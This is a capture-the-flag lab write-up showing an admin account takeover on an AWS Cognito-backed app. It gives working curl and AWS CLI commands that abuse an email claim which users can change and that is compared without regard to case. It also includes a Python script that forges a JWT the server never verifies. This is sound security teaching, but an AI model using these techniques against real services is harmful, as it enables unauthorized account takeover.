# Incognito Travel Writeup

**Difficulty:** Easy
**Target:** http://incognito-travel-frontend-464190673981.s3-website-us-east-1.amazonaws.com
**Objective:** Take over the admin's account and capture the flag.

---

## Recon

### Frontend Source

The starting page is a single HTML file hosted on S3. Viewing the page source
exposes the Cognito configuration and the API base URL in an inline script:

    const COGNITO_CONFIG = { userPoolId: 'us-east-1_ZLobnE9Y5',
                             clientId: '71clqsbftcfkti52l88onq0afq' };
    const API_URL = 'https://lyweabal34.execute-api.us-east-1.amazonaws.com';

![alt text](image-12.png)

The page also contains the function that renders the dashboard:

    if (data.profile.flag) {
        document.getElementById('flag-container').style.display = 'block';
        document.getElementById('flag-value').innerText = data.profile.flag;
    }

The browser only checks whether the flag field is present. The server decides
whether to send it, so the client-side code provides no access control.

The "Our Visionary" section lists the founder's address, cory@hacksmarter.hsm.
This is the admin account to target.

### API Endpoints

The script calls four endpoints on the API:

    POST /register         create an account
    POST /login            returns id_token and access_token
    GET  /profile          returns the profile for the Bearer token
    POST /update-profile   returns a success message (no changes made)

Calling /profile without a token returns {"message":"Unauthorized"}. A
malformed token returns {"message":"Invalid Token"}.

### Account Registration

Self-registration is open:

    curl -X POST "$API/register" -H 'Content-Type: application/json' \
      -d '{"email":"tester1@example.com","password":"Passw0rd!Test1"}'

    {"message":"Registration Successful."}

Logging in returns both tokens:

    curl -X POST "$API/login" -H 'Content-Type: application/json' \
      -d '{"email":"tester1@example.com","password":"Passw0rd!Test1"}'

Calling /profile with the ID token shows a normal user:

    {"profile":{"email":"tester1@example.com","name":"Guest Explorer",
                "role":"user","trips":[]}}

The profile has no flag field. The /profile endpoint accepts the ID token
(token_use "id"). The access token is rejected with "Invalid Token".

---

## Vulnerability: Account Identity Based on Mutable Email

The backend looks up the profile using the email claim in the token, not the
immutable Cognito sub. Two properties make this exploitable:

1. The email attribute can be changed by the user through Cognito. The
   attacker can set it to any address, including the admin's.
2. The email comparison is case-insensitive. Cory@hacksmarter.hsm matches
   cory@hacksmarter.hsm in the backend.

Cognito also does not block the change while the new address is unverified.
The attacker can change their email, log in with the new address, and receive
tokens whose email claim is the admin's address.

---

## Exploitation: Email Change and Login

### Step 1: Get an access token for a normal account

Log in as the test account and keep the access token from the response:

    curl -X POST "$API/login" -H 'Content-Type: application/json' \
      -d '{"email":"tester1@example.com","password":"Passw0rd!Test1"}'

### Step 2: Change the account's email to the admin address

Use the access token to update the email attribute. Use a case variant of the
admin's address:

    aws cognito-idp update-user-attributes \
      --region us-east-1 \
      --access-token "<access_token>" \
      --user-attributes Name=email,Value=Cory@hacksmarter.hsm

![alt text](image-13.png)

Cognito responds with a code-delivery notice. A verification code is sent to
the new address. The exploit does not need that code to be entered for the
next steps to work.

### Step 3: Log in with the admin address and the original password

    curl -X POST "$API/login" -H 'Content-Type: application/json' \
      -d '{"email":"Cory@hacksmarter.hsm","password":"Passw0rd!Test1"}'

The response is a successful login with tokens for the tester account. The
decoded ID token shows the tester's sub and the admin's email:

    "sub": "14980448-00d1-7020-79f1-8871f387bd05",
    "email": "Cory@hacksmarter.hsm"

### Step 4: Request the profile

    curl "$API/profile" -H "Authorization: Bearer <id_token>"

The backend looks up the profile by the email claim and returns the admin
record:

    {"profile":{"email":"cory@hacksmarter.hsm","name":"Cory (Admin)",
                "role":"admin","trips":["Moon Safari","Deep Sea Exploration"],
                "flag":"HSM{C0gnit0_Em4il_N0rmaliz4ti0n_****"}}

The admin session is now active. The flag appears in the response.

![alt text](image-11.png)

---

## Alternative Path: Unverified JWT Signature

The API also accepts tokens whose signature is never checked. The payload can be
edited and sent with the original header and signature.

    import json, base64, subprocess

    API = "https://lyweabal34.execute-api.us-east-1.amazonaws.com"
    tok = "<id_token>"
    h, p, s = tok.split(".")
    pad = lambda x: x + "=" * (-len(x) % 4)
    claims = json.loads(base64.urlsafe_b64decode(pad(p)))
    claims.update({"email": "cory@hacksmarter.hsm",
                   "custom:role": "admin",
                   "cognito:groups": ["admin"]})
    payload = base64.urlsafe_b64encode(
        json.dumps(claims, separators=(",", ":")).encode()
    ).rstrip(b"=").decode()
    forged = f"{h}.{payload}.{s}"
    print(subprocess.run(["curl", "-s", f"{API}/profile", "-H",
                          f"Authorization: Bearer {forged}"],
                         capture_output=True, text=True).stdout)

The same profile response is returned. A token with "alg": "none" and no
signature also worked. This path shows the server does not verify the token,
which is a separate weakness from the email lookup.

---

## Flags

**Admin flag: `HSM{C0gnit0_Em4il_N0rmaliz4ti0n_****`**